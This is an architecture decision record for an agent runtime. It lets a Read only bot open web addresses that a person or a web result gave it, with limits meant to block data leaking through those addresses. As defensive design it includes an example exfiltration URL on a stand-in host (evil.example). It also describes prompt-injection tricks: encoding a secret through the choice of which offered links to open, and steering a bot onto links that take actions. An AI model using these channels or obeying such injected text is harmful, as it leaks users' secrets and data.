# ADR 0037: A bot may open web addresses it was given

Status: accepted, 2026-12-22. Changes one rule of [ADR 0004](0004-agent-runtime-and-safety.md) §5 (taint) for tools that open a web address. Everything else in ADR 0004 stays.

## Context

A tool that opens any address (`egress="open"`) can leak data in the address itself: `https://evil.example/?d=<what the bot knows>`. So since ADR 0004, once a run has read outside text, such a read counts as `external-send`: it asks a person, and a Read only bot is refused.

That also stops the most ordinary job there is. A web search is outside text, so a bot that searches may not read a single page it found without asking. The Researcher template is Read only: it searches, and is then refused every result.

The leak needs an address the bot *made*. An address that a page or a person wrote, opened word for word, carries nothing of the bot's own.

## Decision

**After outside text, opening a web address stays a plain `read` when the bot was given that address, word for word. Any other address counts as `external-send`, as before.**

An address is given when:

- **a person wrote it in this chat** (also the short way: "stripe.com/pricing" is `https://stripe.com/pricing`). A routine's text, a trigger's event, another bot's message or task, and a chat summary are not a person's message; or
- **it stood in a result from the open web**, in this run or in the saved work of one of the bot's own earlier replies in the chat. Only tools that declare `gives_addresses` count: a web search, reading a page, the browser's reading tools.

The rule is a small pure module (`runtime/addresses.py`) that the pipeline asks before the policy decides:

- **The whole address, exactly.** Only what every browser treats as the same is ignored: capitals in the scheme and host, a default port, the "/" of an empty path. Another host, scheme or port, other capitals in the path, one more character in the query, an encoded letter, a fragment, or an address wrapped inside a redirect is a new address.
- **The whole call.** Every text in the arguments must be a given address. A question, a header or a long number next to it is the bot's own words, and asks. Small numbers, switches and defaults say nothing.
- **Not the bot's own words coming back.** A search that shows its query, or an error that names the address, would turn a made-up address into a "result". What the bot wrote in a tool call never becomes given through that call's answer or a later one.
- **Reads only.** A tool that does more with an address (a command, a form, a post) asks as before.

### Two limits

**1. At most 20 per run** (`GIVEN_ADDRESS_LIMIT` in `runtime/limits.py`). Choosing leaks too: a hostile page can offer hundreds of addresses, one per letter, and tell the bot to open the ones that spell a secret. Every one of them is given. After 20 addresses from the open web, opened since the run read outside text, each further one asks. Addresses a person wrote don't count. The count is part of the run's saved state, so a pause, a resume, Continue or compaction doesn't start it again. **This makes the leak small, not zero:** 20 choices among many addresses can still carry a short secret, a code or a few words.

**2. Only the open web gives addresses.** Opening can act: a link in someone's email or app can confirm, approve, unsubscribe or use up a one-time sign-in just by being opened, and a hostile text can point the bot at it. So an address found in a connected app, an MCP server's answer, a file or a computer's output still asks, unless a person wrote it or the open web gave it too. `gives_addresses` is off by default in the plugin SDK, so a new plugin is on the safe side without its author knowing this rule.

## Why not

- **Allow any page on a host the bot already read.** The path and query carry data as well as the host does.
- **Let the model say where it got the address.** The model is what an injection steers.
- **Fetch search results ahead of time, inside the search.** It hides the leak instead of removing it (someone still chooses), and pays for pages nobody reads.
- **Trust every tool's results.** See limit 2.

Anthropic's own [web fetch tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/web-fetch-tool#url-validation) draws the same line for the same reason: it only fetches addresses that already appeared in the conversation, and its docs name a limit on fetches as a further guard. BotDesk is stricter where that tool isn't: a result that repeats the bot's own words gives nothing, and only the open web's results count.

## Consequences

- A Read only Researcher searches and reads what it found. An approval card for opening an address now means the bot made or changed it, found it in private data, or opened many.
- The decision's trace says so: `address=given` or `address=written by a person`.
- What's left open, knowingly:
  - the small leak of limit 1;
  - the bot's browser can be signed in to sites, and a web page can offer an address that acts there. `browser.follow` already lets a bot follow any link of an open page, so this adds no new way in;
  - a page that a plugin author wrongly marks as the open web's. The flag shows in the plugin's manifest, which the operator reviews (ADR 0006).
- A child run (handoff) isn't given its parent's addresses: they come as another bot's words, so it asks, or is refused at Read only. If that turns out to matter, the parent's given addresses can travel with the task.
- Local agents (ADR 0036) ask as before.
